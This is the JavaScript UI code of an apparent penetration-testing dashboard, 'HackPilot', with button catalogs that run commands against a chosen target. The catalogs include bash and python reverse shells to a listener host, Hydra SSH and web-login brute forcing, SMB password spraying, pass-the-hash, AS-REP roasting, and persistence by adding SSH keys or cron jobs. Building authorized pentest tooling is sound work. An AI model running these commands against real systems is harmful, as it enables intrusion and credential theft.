'use strict';
// ---- estado local de la UI ----
const UI = { cwd: '~', ports: [], findings: [], ip: null, name: null, running: false };
const svcName = {};
const hasBackend = () => !!(window.pywebview && window.pywebview.api);
const api = () => window.pywebview.api;

const $ = s => document.querySelector(s);
const el = (h) => { const d = document.createElement('div'); d.innerHTML = h; return d.firstElementChild; };

// ---- terminal ----
const body = $('#termbody'), cmdIn = $('#cmd'), ps = $('#ps'), runEl = $('#running');
const esc = s => String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');
function termLine(cls, s){ const d=document.createElement('div'); d.className=cls; d.innerHTML=esc(s); body.appendChild(d); body.scrollTop=body.scrollHeight; }
function setRunning(v){ UI.running=v; runEl.classList.toggle('hide',!v); }

const history=[]; let hidx=0;
cmdIn.addEventListener('keydown', e=>{
  if(e.key==='Enter'){
    const v=cmdIn.value.trim(); if(!v) return;
    history.push(v); hidx=history.length;
    termLine('p', promptStr());
    termLine('cmd', '$ '+v);
    cmdIn.value='';
    runCmd(v);
  } else if(e.key==='ArrowUp'){ if(history.length){ hidx=Math.max(0,hidx-1); cmdIn.value=history[hidx]||''; e.preventDefault(); } }
  else if(e.key==='ArrowDown'){ if(history.length){ hidx=Math.min(history.length,hidx+1); cmdIn.value=history[hidx]||''; e.preventDefault(); } }
  else if(e.key==='c' && e.ctrlKey){ if(UI.running){ if(hasBackend()) api().cancel(); setRunning(false); termLine('m','^C'); } }
});
function promptStr(){ const base=UI.cwd.split('/').pop()||UI.cwd; return base+' ❯'; }

function launch(c){ history.push(c); hidx=history.length; termLine('p',promptStr()); termLine('cmd','$ '+c); runCmd(c); }
function runCmd(v){
  if(hasBackend()){
    if(v.split(' ')[0]==='ia'){ api().ask_ai(v.slice(3)); return; }
    setRunning(true); api().run_command(v); return;
  }
  // ---- fallback demo (sin backend, p. ej. en navegador) ----
  const k=v.split(' ')[0];
  if(k==='clear'){ body.innerHTML=''; return; }
  if(k==='nmap'){ termLine('out','Starting Nmap 7.95 ...'); termLine('out','22/tcp open ssh'); termLine('out','80/tcp open http'); hpOn('service',{port:'22',svc:'ssh'}); hpOn('service',{port:'80',svc:'http'}); termLine('m','— demo (sin backend) —'); return; }
  termLine('m', k+': demo de interfaz (ejecuta de verdad al abrir con python3 app.py)');
}

// ---- puente backend → UI ----
window.hpOn = function(event, p){
  if(event==='line'){ termLine(p.t==='cmd'?'cmd':(p.t==='err'?'err':'out'), p.t==='cmd'?('$ '+p.s):p.s); }
  else if(event==='done'){ setRunning(false); termLine('m','— fin (exit '+p.code+') —'); }
  else if(event==='cwd'){ UI.cwd=p; ps.textContent=promptStr(); }
  else if(event==='clear'){ body.innerHTML=''; }
  else if(event==='service'){ addService(p.port,p.svc); }
  else if(event==='finding'){ const d=(p.svc||'')+(p.cve?(' '+p.cve):'')+(p.cvss?(' · CVSS '+p.cvss):''); addFinding(p.sev,p.where,d); }
  else if(event==='toast'){ termLine('m','• '+p); }
  else if(event==='intel'){ UI.intel=p; setRunning(false); termLine('m','• análisis listo — abre «Análisis inteligente»'); goSection('analisis'); renderNextStep(); }
  else if(event==='record'){ $('#rec-ind').classList.toggle('hide',!p.on); if(p.on&&p.path) termLine('m','● grabando en '+p.path); else if(!p.on) termLine('m','● grabación detenida'); }
  else if(event==='sysinfo'){ if(p.cpu!=null)$('#m-cpu').textContent=p.cpu+'%'; if(p.ram!=null)$('#m-ram').textContent=p.ram+'%'; }
};

// ---- servicios + fases ----
const SVCCOL={web:'var(--cyan)',ssh:'var(--amber)',smb:'var(--pink)',other:'var(--purple)'};
function svcCat(port){ const w=['80','443','8080','8000','8443','8888','8081','3000']; if(w.includes(port))return'web'; if(port==='22')return'ssh'; if(['139','445'].includes(port))return'smb'; return'other'; }
function addService(port,svc){
  if(UI.ports.includes(port))return; UI.ports.push(port); UI.ports.sort((a,b)=>a-b); svcName[port]=svc;
  const box=$('#svc'); if(box.querySelector('.muted'))box.innerHTML='';
  box.appendChild(el(`<div class="svc"><span class="dot" style="background:${SVCCOL[svcCat(port)]}"></span><span style="flex:1"><b>${port}</b>/tcp ${esc(svc)}</span></div>`));
  $('#s-ports').textContent=UI.ports.length; $('#s-ports2').textContent=UI.ports.length+' abiertos';
  refreshPhases(); refreshProgress();
}
function addFinding(sev,where,desc){
  UI.findings.push({sev,where,desc});
  const box=$('#findings'); if(box.querySelector('.muted'))box.innerHTML='';
  const cls=sev==='CRIT'?'crit':sev==='ALTO'?'alto':'medio';
  box.appendChild(el(`<div class="find"><span class="sev ${cls}">${sev}</span><span>${esc(where)} ${esc(desc)}</span></div>`));
  $('#s-find').textContent=UI.findings.length; refreshPhases(); refreshProgress();
}
function phaseState(){ if(!UI.ip||!UI.ports.length)return'recon'; if(!UI.findings.length)return'enum'; return'exp'; }
function refreshPhases(){
  const order=['recon','enum','exp','post','rep'], cur=phaseState(), ci=order.indexOf(cur);
  order.forEach((ph,i)=>{ const s=document.querySelector(`.step[data-ph="${ph}"]`); if(!s)return;
    s.classList.remove('done','cur','pend'); s.classList.add(i<ci?'done':i===ci?'cur':'pend');
    const ic=s.querySelector('.chk i'); ic.className='ti '+(i<ci?'ti-circle-check':i===ci?'ti-circle-dot':'ti-circle'); });
  renderNextStep();
}
function goTerm(){ if(cmdIn) cmdIn.focus(); }
function renderNextStep(){
  const nx=$('#nextstep'); if(!nx) return;
  if(!UI.ip){ nx.innerHTML='Fija el objetivo (IP) arriba y pulsa <b>FIJAR</b>.'; return; }
  let items=[];
  if(!UI.ports.length){
    items.push(['Correr Nmap completo','nmap -sS -p- -T4 --min-rate 2000 -oA nmap/allports {IP}']);
    items.push(['O análisis automático','__analyze__']);
  } else {
    const seen=new Set();
    detectedKinds().forEach(k=>(SVC_SUGG[k]||[]).forEach(a=>{ if(seen.has(a[1])||items.length>=5)return; seen.add(a[1]); items.push(a); }));
    if(!items.length) items.push(['Enumerar servicios','nmap -sVC -oA nmap/serv {IP}']);
  }
  nx.innerHTML='';
  const row=document.createElement('div'); row.className='act-row';
  items.forEach(a=>{ const b=mkBtn(a[0],'var(--green)','#1c5a3e'); b.onclick=()=>{ runAction(a[1]); goTerm(); }; row.appendChild(b); });
  nx.appendChild(row);
  if(UI.intel && UI.intel.next && UI.intel.next.length){
    const t=el('<div style="margin-top:8px;font-size:11px" class="muted"></div>');
    t.innerHTML=UI.intel.next.map(n=>'→ '+esc(n)).join('<br>');
    nx.appendChild(t);
  }
}
function refreshProgress(){
  const order=['recon','enum','exp','post','rep'], cur=phaseState(), ci=order.indexOf(cur);
  const pct=Math.round(100*(ci+ (cur==='exp'&&UI.findings.length?1:0.5))/5);
  const p=Math.min(100,pct); $('#s-pct').textContent=p+'%'; $('#s-ring').style.setProperty('--pct',p+'%');
}

// ---- fijar objetivo ----
$('#btn-fijar').onclick=()=>{
  const name=$('#in-name').value.trim(), ip=$('#in-ip').value.trim(), dom=$('#in-dom').value.trim();
  UI.ip=ip||null; UI.name=name||null;
  $('#s-ip').textContent=(ip||'—')+(dom?(' · '+dom):''); $('#s-name').textContent=name||'—';
  $('#st-ip').textContent=ip||'sin objetivo';
  if(hasBackend()) api().set_target(name,ip,dom).then(st=>{ if(st&&st.cwd){UI.cwd=st.cwd;ps.textContent=promptStr();} loadNotes(); });
  else { UI.cwd= name? ('~/hackpilot/'+name): '~'; ps.textContent=promptStr(); }
  refreshPhases(); refreshProgress();
};

// ---- acciones rápidas ----
document.querySelectorAll('.qtool').forEach(q=>q.onclick=()=>{
  let c=q.dataset.cmd.replace(/\{IP\}/g, UI.ip||'<IP>');
  if(c.includes('<IP>')){ termLine('err','Fija el objetivo (IP) arriba primero.'); return; }
  launch(c);
});

// ---- navegación ----
const VIEWS={
  proyectos:['ti-folders','Proyectos / Sesiones','Gestiona varios objetivos/campañas sin mezclar información.'],
  scanner:['ti-radar','Scanner inteligente','Descubrimiento de puertos y servicios con Nmap en segundo plano.'],
  analisis:['ti-brain','Análisis inteligente','HackPilot corre el recon e identifica por ti: puertos, versiones, exploits, shares, mounts y el siguiente paso.'],
  osint:['ti-world-search','OSINT','Subdominios, correos, metadatos y huella pública del objetivo.'],
  mapa:['ti-affiliate','Cartografía de red','Mapa de activos, IPs, puertos y relaciones.'],
  servicios:['ti-server-2','Servicios y versiones','Detalle por puerto: servicio, versión, banner y CVEs.'],
  vulns:['ti-bug','Vulnerabilidades','Análisis y validación priorizada por CVSS.'],
  exploit:['ti-crosshair','Explotación','Explotación controlada dentro del alcance autorizado.'],
  shells:['ti-terminal','Shells / Sesiones','Sesiones activas (reverse shells, Sliver, Meterpreter).'],
  privesc:['ti-arrow-big-up-lines','Escalada de privilegios','SUID, sudo, kernel, servicios mal configurados.'],
  lateral:['ti-arrows-shuffle','Movimiento lateral','Pivoting entre hosts e identidades.'],
  persist:['ti-anchor','Persistencia simulada','Mecanismos de persistencia para la simulación.'],
  informes:['ti-file-text','Informes','Informe técnico y ejecutivo con hallazgos y evidencias.'],
  evidencias:['ti-folder','Gestión de evidencias','Repositorio central con hash de integridad.'],
  tools:['ti-tools','Herramientas','Lanzadores e integraciones (Nmap, Burp, Metasploit, Sliver…).'],
  ref:['ti-book','Referencia','Base de conocimiento, cheatsheets y TTPs.'],
  doctor:['ti-stethoscope','Doctor','Estado de dependencias e instalación de faltantes.'],
};
const vDash=document.querySelector('[data-view="dashboard"]'), vGen=document.querySelector('[data-view="generic"]');
document.querySelectorAll('#nav a').forEach(a=>a.onclick=()=>{
  document.querySelectorAll('#nav a').forEach(x=>x.classList.remove('active')); a.classList.add('active');
  const v=a.dataset.v;
  if(v==='dashboard'){ vDash.classList.remove('hide'); vGen.classList.add('hide'); return; }
  vDash.classList.add('hide'); vGen.classList.remove('hide');
  const d=VIEWS[v]||['ti-home',a.textContent.trim(),''];
  $('#gv-ico').className='ti '+d[0]; $('#gv-title').textContent=d[1];
  if(v==='vulns'){ renderVulns(); }
  else if(v==='evidencias'){ renderEvidence(); }
  else if(v==='servicios'){ renderServices(); }
  else if(v==='analisis'){ renderIntel(); }
  else { $('#gv-desc').innerHTML=esc(d[2]); }
  if(v!=='analisis') renderActions(v);
});
function renderIntel(){
  const box=$('#gv-desc'); const p=UI.intel;
  if(!p){ box.innerHTML='<span class="muted">Aún no hay análisis. Fija el objetivo y pulsa <b style="color:var(--green)">⚡ Analizar</b> (arriba). HackPilot corre el recon y te identifica puertos, versiones, exploits, shares, mounts y el siguiente paso.</span>'; return; }
  const sect=(t,inner)=>`<div class="panel" style="margin-bottom:10px"><h3>${t}</h3>${inner}</div>`;
  let svc=p.services.length? '<table style="width:100%;font-size:12px;border-collapse:collapse"><tr style="color:var(--muted);text-align:left"><th style="padding:4px">Puerto</th><th>Servicio</th><th>Versión</th></tr>'+p.services.map(s=>`<tr style="border-top:1px solid #15202f"><td style="padding:4px"><b>${esc(s.port)}</b>/tcp</td><td>${esc(s.name)}</td><td>${esc((s.product+' '+s.version).trim())||'—'}</td></tr>`).join('')+'</table>' : '<span class="muted">sin servicios</span>';
  let exp=p.exploits.length? p.exploits.map(e=>`<div style="padding:5px 0;border-bottom:1px solid #15202f"><b style="color:var(--amber)">${esc(e.service)}</b> — ${e.count} exploit(s)<br><span class="muted" style="font-size:11px">${e.top.map(esc).join('<br>')}</span></div>`).join('') : '<span class="muted">sin exploits conocidos para las versiones detectadas</span>';
  let sh=p.shares.length? p.shares.map(s=>`<code>${esc(s)}</code>`).join(' · ') : '<span class="muted">—</span>';
  let mo=p.mounts.length? p.mounts.map(s=>`<code>${esc(s)}</code>`).join(' · ') : '<span class="muted">—</span>';
  let nx=p.next.map(n=>`<div style="padding:3px 0">→ ${esc(n)}</div>`).join('');
  box.innerHTML =
    sect(`<i class="ti ti-server-2"></i> Servicios y versiones · ${p.ports.length} puertos`, svc)+
    sect(`<i class="ti ti-bug" style="color:var(--amber)"></i> Exploits sugeridos (searchsploit)`, exp)+
    sect(`<i class="ti ti-folder-share"></i> Shares SMB`, sh)+
    sect(`<i class="ti ti-database-share"></i> Mounts NFS`, mo)+
    sect(`<i class="ti ti-arrow-guide" style="color:var(--green)"></i> Siguiente paso`, nx);
}
const anBtn=document.getElementById('btn-analyze');
if(anBtn) anBtn.onclick=()=>{
  if(!UI.ip){ termLine('err','Fija el objetivo (IP) arriba primero.'); return; }
  termLine('m','• analizando… (nmap + searchsploit + SMB/NFS), puede tardar un poco');
  setRunning(true);
  if(hasBackend()) api().analyze(); else { termLine('m','(demo) análisis solo con backend'); setRunning(false); }
};

// ---- catálogo base por sección (siempre disponible) ----
const ACTIONS={
  scanner:[
    ['Ping (¿vivo?)','ping -c1 -W2 {IP}'],
    ['Nmap · todos los puertos TCP','nmap -sS -p- -T4 --min-rate 2000 -oA nmap/allports {IP}'],
    ['Nmap · versiones + scripts','nmap -sVC -oA nmap/serv {IP}'],
    ['Nmap · UDP top 100','sudo nmap -sU --top-ports 100 --open -oN nmap/udp.nmap {IP}'],
    ['Nmap · scripts vuln','nmap -sV --script vuln -oA nmap/vuln {IP}'],
    ['Análisis automático (identifica por ti)','__analyze__'],
  ],
  osint:[
    ['whois','whois {IP}'],
    ['Subdominios (subfinder)','subfinder -d {DOM}'],
    ['DNS (dig ANY)','dig any {DOM} @{IP}'],
    ['Transferencia de zona (AXFR)','dig axfr {DOM} @{IP}'],
  ],
  mapa:[
    ['Descubrir hosts (ping sweep)','nmap -sn {IP}/24 -oN nmap/hosts.nmap'],
    ['Traceroute','traceroute {IP}'],
  ],
  servicios:[
    ['Nmap versiones + scripts','nmap -sVC -oA nmap/serv {IP}'],
    ['Banners (whatweb)','whatweb http://{IP}'],
    ['Re-analizar todo','__analyze__'],
  ],
  vulns:[
    ['Nmap vuln scan (CVE/CVSS)','nmap -sV --script vuln -oA nmap/vuln {IP}'],
    ['Searchsploit (desde serv.nmap)','searchsploit --nmap nmap/serv.nmap'],
  ],
  exploit:[
    ['Buscar exploits del escaneo','searchsploit --nmap nmap/serv.nmap'],
    ['Copiar un exploit por ID','searchsploit -m <id>'],
    ['Metasploit','msfconsole -q'],
    ['SQLMap (web)','sqlmap -u "http://{IP}/?id=1" --batch'],
    ['Hydra · SSH','hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ssh://{IP}'],
    ['Hydra · login web','hydra -L users.txt -P rockyou.txt {IP} http-post-form "/login:user=^USER^&pass=^PASS^:F=incorrect"'],
  ],
  shells:[
    ['Listener (nc)','nc -lvnp 4444'],
    ['Listener (rlwrap+nc)','rlwrap nc -lvnp 4444'],
    ['Servir archivos','python3 -m http.server 8000'],
    ['Estabilizar TTY','python3 -c "import pty;pty.spawn(\'/bin/bash\')"'],
    ['Reverse shell bash','bash -i >& /dev/tcp/{LHOST}/4444 0>&1'],
    ['Reverse shell python','python3 -c \'import socket,os,pty;s=socket.socket();s.connect(("{LHOST}",4444));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn("/bin/bash")\''],
  ],
  privesc:[
    ['sudo -l','sudo -l'],
    ['id / grupos','id'],
    ['Buscar SUID','find / -perm -4000 -type f 2>/dev/null'],
    ['Capabilities','getcap -r / 2>/dev/null'],
    ['Cron del sistema','cat /etc/crontab; ls -la /etc/cron.*'],
    ['¿/etc/passwd escribible?','ls -l /etc/passwd'],
    ['Kernel / SO','uname -a; cat /etc/os-release'],
    ['Descargar linpeas','wget https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh -O loot/linpeas.sh && chmod +x loot/linpeas.sh'],
    ['Correr linpeas','loot/linpeas.sh | tee loot/linpeas.txt'],
  ],
  lateral:[
    ['netexec smb (spray)','netexec smb {IP} -u users.txt -p pass.txt'],
    ['psexec (impacket)','impacket-psexec DOM/USER@{IP}'],
    ['wmiexec (impacket)','impacket-wmiexec DOM/USER@{IP}'],
    ['Pass-the-hash (evil-winrm)','evil-winrm -i {IP} -u Administrator -H <hash>'],
    ['BloodHound (recolección)','bloodhound-python -d {DOM} -u USER -p PASS -ns {IP} -c all'],
  ],
  persist:[
    ['Añadir clave SSH','mkdir -p ~/.ssh && echo "<tu_pubkey>" >> ~/.ssh/authorized_keys'],
    ['Cron de persistencia','(crontab -l 2>/dev/null; echo "* * * * * <cmd>") | crontab -'],
  ],
  tools:[
    ['Nmap','nmap -sCV {IP}'],['Gobuster','gobuster dir -u http://{IP} -w /usr/share/wordlists/dirb/common.txt -t 40'],
    ['Nikto','nikto -h http://{IP}'],['enum4linux-ng','enum4linux-ng -A {IP}'],
    ['smbclient','smbclient -L //{IP}/ -N'],['smbmap','smbmap -H {IP}'],
    ['ffuf','ffuf -u http://{IP}/FUZZ -w /usr/share/wordlists/dirb/common.txt'],['feroxbuster','feroxbuster -u http://{IP}'],
    ['showmount (NFS)','showmount -e {IP}'],['evil-winrm','evil-winrm -i {IP} -u USER -p PASS'],
  ],
  doctor:[
    ['Ver herramientas instaladas','for t in nmap gobuster ffuf feroxbuster nikto whatweb hydra enum4linux-ng smbclient smbmap searchsploit netexec impacket-psexec evil-winrm kerbrute showmount; do command -v $t >/dev/null && echo "[ok] $t" || echo "[falta] $t"; done'],
    ['Instalar faltantes (apt)','sudo apt update && sudo apt install -y nmap gobuster ffuf feroxbuster nikto whatweb hydra smbclient smbmap exploitdb nfs-common'],
    ['impacket + evil-winrm','sudo apt install -y python3-impacket evil-winrm'],
    ['Arreglar netexec','pipx install netexec || pip install --break-system-packages -U netexec'],
  ],
};

// ---- motor de sugerencias según lo detectado (puertos/servicios) ----
const SVC_SUGG={
  ftp:  [['FTP anónimo','ftp {IP}'],['Exploits del servicio FTP','searchsploit <producto_ftp>']],
  ssh:  [['Fuerza bruta SSH','hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ssh://{IP}']],
  http: [['Directorios (gobuster)','gobuster dir -u http://{IP} -w /usr/share/wordlists/dirb/common.txt -t 40'],['Nikto','nikto -h http://{IP}'],['whatweb','whatweb http://{IP}'],['Exploits web (searchsploit)','searchsploit <cms/versión>']],
  smb:  [['enum4linux-ng','enum4linux-ng -A {IP}'],['Listar shares','smbclient -L //{IP}/ -N'],['smbmap','smbmap -H {IP}'],['netexec smb','netexec smb {IP} -u "" -p ""']],
  nfs:  [['Ver exports NFS','showmount -e {IP}'],['Montar export','sudo mkdir -p /mnt/nfs && sudo mount -t nfs {IP}:/ruta /mnt/nfs']],
  rpc:  [['Ver exports NFS','showmount -e {IP}']],
  ldap: [['ldapsearch (base)','ldapsearch -x -H ldap://{IP} -s base namingcontexts']],
  kerb: [['Enum usuarios (kerbrute)','kerbrute userenum -d {DOM} --dc {IP} users.txt'],['AS-REP roast (GetNPUsers)','impacket-GetNPUsers {DOM}/ -no-pass -usersfile users.txt -dc-ip {IP} -request -format hashcat']],
  mysql:[['Cliente MySQL','mysql -h {IP} -u root -p'],['Exploits MySQL','searchsploit mysql']],
  mssql:[['mssqlclient','impacket-mssqlclient DOM/USER@{IP} -windows-auth']],
  rdp:  [['Conectar RDP','xfreerdp /u:USER /p:PASS /v:{IP} /cert:ignore']],
  winrm:[['Evil-WinRM','evil-winrm -i {IP} -u USER -p PASS']],
  redis:[['Conectar Redis','redis-cli -h {IP}']],
};
function portKind(port,name){
  name=(name||'').toLowerCase(); port=String(port);
  if(['80','443','8080','8000','8443','8888','8081','3000'].includes(port)||name.includes('http')) return 'http';
  if(port==='21'||name.includes('ftp')) return 'ftp';
  if(port==='22'||name.includes('ssh')) return 'ssh';
  if(['139','445'].includes(port)||name.includes('smb')||name.includes('microsoft-ds')||name.includes('netbios')) return 'smb';
  if(port==='2049'||name.includes('nfs')) return 'nfs';
  if(port==='111'||name.includes('rpcbind')) return 'rpc';
  if(['389','636','3268'].includes(port)||name.includes('ldap')) return 'ldap';
  if(port==='88'||name.includes('kerber')) return 'kerb';
  if(port==='3306'||name.includes('mysql')) return 'mysql';
  if(port==='1433'||name.includes('ms-sql')||name.includes('mssql')) return 'mssql';
  if(port==='3389'||name.includes('rdp')||name.includes('ms-wbt')) return 'rdp';
  if(['5985','5986'].includes(port)||name.includes('winrm')||name.includes('wsman')) return 'winrm';
  if(port==='6379'||name.includes('redis')) return 'redis';
  return null;
}
function detectedKinds(){ const k=new Set(); UI.ports.forEach(p=>{ const x=portKind(p,svcName[p]); if(x)k.add(x); }); return k; }
const VIEW_KINDS={
  scanner:'*', servicios:'*', vulns:'*', privesc:'*', mapa:'*', persist:'*', tools:'*',
  exploit:['ftp','http','smb','nfs','ldap','kerb','mysql','mssql','redis'],
  shells:['http','ftp','smb'],
  osint:['http'],
  lateral:['smb','kerb','ldap','winrm','rdp','mssql'],
};
function contextActions(view){
  const want=VIEW_KINDS[view]; if(!want) return [];
  const out=[], seen=new Set();
  detectedKinds().forEach(k=>{
    if(want!=='*' && !want.includes(k)) return;
    (SVC_SUGG[k]||[]).forEach(a=>{ if(seen.has(a[1]))return; seen.add(a[1]); out.push(a); });
  });
  return out;
}
const subCmd=c=>String(c).replace(/\{IP\}/g,UI.ip||'<IP>').replace(/\{DOM\}/g,($('#in-dom').value.trim()||'<DOM>')).replace(/\{LHOST\}/g,UI.lhost||'<LHOST>');
function runAction(raw){
  if(raw==='__analyze__'){ const b=$('#btn-analyze'); if(b)b.click(); return; }
  const s=subCmd(raw);
  if(s.includes('<IP>')){ termLine('err','Fija el objetivo (IP) arriba primero.'); return; }
  launch(s);
}
function mkBtn(label,color,border){ const b=el('<button class="btn"><i class="ti ti-player-play" style="font-size:12px;vertical-align:-1px"></i> '+esc(label)+'</button>'); b.style.color=color; b.style.borderColor=border; return b; }
function renderActions(v){
  const base=ACTIONS[v]||[], ctx=contextActions(v);
  if(!base.length && !ctx.length) return;
  const box=$('#gv-desc'), wrap=document.createElement('div'); wrap.className='acts';
  if(ctx.length){
    wrap.appendChild(el('<div class="sugg-h"><i class="ti ti-sparkles" style="color:var(--green)"></i> Sugerido para tu objetivo <span class="muted" style="font-weight:400">· según lo detectado</span></div>'));
    const row=document.createElement('div'); row.className='act-row';
    ctx.forEach(a=>{ const b=mkBtn(a[0],'var(--green)','#1c5a3e'); b.onclick=()=>runAction(a[1]); row.appendChild(b); });
    wrap.appendChild(row);
  }
  if(base.length){
    wrap.appendChild(el('<div class="sugg-h" style="margin-top:14px"><i class="ti ti-list"></i> Catálogo</div>'));
    const row=document.createElement('div'); row.className='act-row';
    base.forEach(a=>{
      const b=mkBtn(a[0],'var(--cyan)','var(--line)'); b.onclick=()=>runAction(a[1]);
      const e2=el('<button class="btn" title="editar antes de ejecutar"><i class="ti ti-pencil"></i></button>'); e2.style.color='var(--muted)'; e2.style.borderColor='var(--line)'; e2.style.padding='6px 8px';
      e2.onclick=()=>{ cmdIn.value=subCmd(a[1]); cmdIn.focus(); };
      row.appendChild(b); row.appendChild(e2);
    });
    wrap.appendChild(row);
  }
  wrap.appendChild(el('<p class="muted" style="margin-top:10px;font-size:11px">▶ ejecuta al instante · ✎ lo carga en la terminal para editarlo. Las sugerencias verdes cambian según los puertos/servicios detectados.</p>'));
  box.appendChild(wrap);
}
function renderVulns(){
  const box=$('#gv-desc');
  if(!UI.findings.length){ box.innerHTML='<span class="muted">Sin vulnerabilidades aún. Corre <b>nmap -sV --script vuln -oA nmap/vuln {IP}</b> y se llenan solas.</span>'; return; }
  let h='<table style="width:100%;border-collapse:collapse;font-size:12px">';
  h+='<tr style="color:var(--muted);text-align:left"><th style="padding:6px">Sev</th><th>Dónde</th><th>Servicio</th><th>CVE</th><th>CVSS</th></tr>';
  UI.findings.slice().sort((a,b)=>sevRank(a.sev)-sevRank(b.sev)).forEach(f=>{
    const cls=f.sev==='CRIT'?'crit':f.sev==='ALTO'?'alto':'medio';
    h+=`<tr style="border-top:1px solid #15202f"><td style="padding:6px"><span class="sev ${cls}">${f.sev}</span></td><td>${esc(f.where)}</td><td>${esc(f.svc||'')}</td><td>${esc(f.cve||'—')}</td><td>${f.cvss||'—'}</td></tr>`;
  });
  box.innerHTML=h+'</table>';
}
function renderServices(){
  const box=$('#gv-desc');
  if(!UI.ports.length){ box.innerHTML='<span class="muted">Sin servicios. Corre un escaneo de puertos.</span>'; return; }
  box.innerHTML=UI.ports.map(p=>`<div class="svc"><span class="dot" style="background:${SVCCOL[svcCat(p)]}"></span><span><b>${p}</b>/tcp ${esc(svcName[p]||'')}</span></div>`).join('');
}
function renderEvidence(){
  const box=$('#gv-desc');
  box.innerHTML='<span class="muted">cargando…</span>';
  const show=list=>{
    if(!list||!list.length){ box.innerHTML='<span class="muted">Sin evidencias aún. Capturas, scans de nmap y logs aparecerán aquí con su hash de integridad.</span>'; return; }
    let h='<table style="width:100%;border-collapse:collapse;font-size:12px">';
    h+='<tr style="color:var(--muted);text-align:left"><th style="padding:6px">Archivo</th><th>Tamaño</th><th>sha256</th><th>Hora</th></tr>';
    list.forEach(f=>{ h+=`<tr style="border-top:1px solid #15202f"><td style="padding:6px">${esc(f.name)}</td><td>${f.kb} KB</td><td style="font-family:monospace;color:var(--green)">${esc(f.sha256||'—')}</td><td>${esc(f.mtime||'')}</td></tr>`; });
    box.innerHTML=h+'</table>';
  };
  if(hasBackend()) api().list_evidence().then(show); else show([]);
}
function sevRank(s){ return s==='CRIT'?0:s==='ALTO'?1:s==='MEDIO'?2:3; }
function goSection(v){ const a=document.querySelector(`#nav a[data-v="${v}"]`); if(a)a.click(); }
document.querySelectorAll('[data-go]').forEach(t=>t.onclick=()=>goSection(t.dataset.go));
document.querySelectorAll('#tabs .tab').forEach(t=>t.onclick=()=>{ document.querySelectorAll('#tabs .tab').forEach(x=>x.classList.remove('active')); t.classList.add('active'); if(t.dataset.go) goSection(t.dataset.go); });
document.querySelectorAll('.termtab').forEach(t=>t.onclick=()=>{ if(t.id==='tt-clear'){ body.innerHTML=''; return; } if(t.dataset.go){ goSection(t.dataset.go); return; } document.querySelectorAll('.termtab').forEach(x=>x.classList.remove('active')); t.classList.add('active'); });
// refrescar: sysinfo + re-parsear nmap
const rbtn=document.getElementById('btn-refresh');
if(rbtn) rbtn.onclick=()=>{ if(hasBackend()){ api().sysinfo().then(p=>window.hpOn('sysinfo',p)); api().parse_nmap(false); api().get_findings().then(fs=>{(fs||[]).forEach(f=>window.hpOn('finding',f));}); } termLine('m','• actualizado'); };

// ---- reloj ----
let s=0; setInterval(()=>{ s++; const h=String(Math.floor(s/3600)).padStart(2,'0'),m=String(Math.floor(s%3600/60)).padStart(2,'0'),x=String(s%60).padStart(2,'0'); $('#t-clock').textContent=`${h}:${m}:${x}`; },1000);

// ---- grabar, notas, atajos ----
function toggleRecord(){ if(hasBackend()) api().toggle_record(); else { const on=!$('#rec-ind').classList.contains('hide')?false:true; $('#rec-ind').classList.toggle('hide',!on); termLine('m', on?'● (demo) grabando':'● grabación detenida'); } }
const recBtn=document.getElementById('btn-record'); if(recBtn) recBtn.onclick=toggleRecord;
const notesTA=document.getElementById('notes-ta');
function saveNotes(){ if(hasBackend()) api().save_notes(notesTA.value).then(r=>{ termLine('m', r&&r.ok?('• notas guardadas en '+r.path):'• no se pudieron guardar las notas'); }); else termLine('m','• (demo) notas guardadas'); }
const snBtn=document.getElementById('btn-savenotes'); if(snBtn) snBtn.onclick=saveNotes;
function loadNotes(){ if(hasBackend()) api().load_notes().then(t=>{ if(t) notesTA.value=t; }); }

document.addEventListener('keydown', e=>{
  if(!e.ctrlKey) return;
  const k=e.key.toLowerCase();
  if(k==='k'){ cmdIn.focus(); e.preventDefault(); }
  else if(k==='l'){ body.innerHTML=''; e.preventDefault(); }
  else if(k==='g'){ toggleRecord(); e.preventDefault(); }
  else if(k==='s'){ saveNotes(); e.preventDefault(); }
});

// ---- zoom (botones A- / A+, Ctrl + / Ctrl - / Ctrl 0, y Ctrl+rueda) ----
let _zoom = parseFloat(localStorage.getItem('hp_zoom')) || 1;
function zlbl(){ const l=$('#z-lbl'); if(l) l.textContent=Math.round(_zoom*100)+'%'; }
function applyZoom(){ _zoom=Math.min(2,Math.max(0.6,_zoom)); document.body.style.zoom=_zoom; document.documentElement.style.zoom=_zoom; localStorage.setItem('hp_zoom',_zoom); zlbl(); }
applyZoom();
{ const zi=$('#z-in'),zo=$('#z-out'); if(zi)zi.onclick=()=>{_zoom+=0.1;applyZoom();}; if(zo)zo.onclick=()=>{_zoom-=0.1;applyZoom();}; }
// ---- fases clicables (saltan a su sección) ----
const PH_SEC={recon:'scanner',enum:'servicios',exp:'exploit',post:'privesc',rep:'informes'};
document.querySelectorAll('.flow .step').forEach(s=>{ s.style.cursor='pointer'; s.title='Ir a esta fase'; s.onclick=()=>{ const sec=PH_SEC[s.dataset.ph]; if(sec) goSection(sec); }; });
// ---- redimensionar paneles (persistente) ----
(function(){
  const root=document.documentElement.style;
  const rt=localStorage.getItem('hp_termh'); if(rt) root.setProperty('--termh',rt);
  const rr=localStorage.getItem('hp_rightw'); if(rr) root.setProperty('--rightw',rr);
  function drag(handle,move){ if(!handle)return; handle.addEventListener('mousedown',e=>{ e.preventDefault(); const mv=ev=>move(ev); const up=()=>{document.removeEventListener('mousemove',mv);document.removeEventListener('mouseup',up);document.body.style.userSelect='';}; document.body.style.userSelect='none'; document.addEventListener('mousemove',mv); document.addEventListener('mouseup',up); }); }
  drag($('#rsz-term'), ev=>{ const h=Math.min(window.innerHeight-170,Math.max(90,window.innerHeight-ev.clientY-26)); root.setProperty('--termh',h+'px'); localStorage.setItem('hp_termh',h+'px'); });
  drag($('#rsz-right'), ev=>{ const w=Math.min(520,Math.max(170,window.innerWidth-ev.clientX)); root.setProperty('--rightw',w+'px'); localStorage.setItem('hp_rightw',w+'px'); });
})();
document.addEventListener('keydown', e=>{
  if(!e.ctrlKey) return;
  if(e.key==='+'||e.key==='='){ _zoom+=0.1; applyZoom(); e.preventDefault(); }
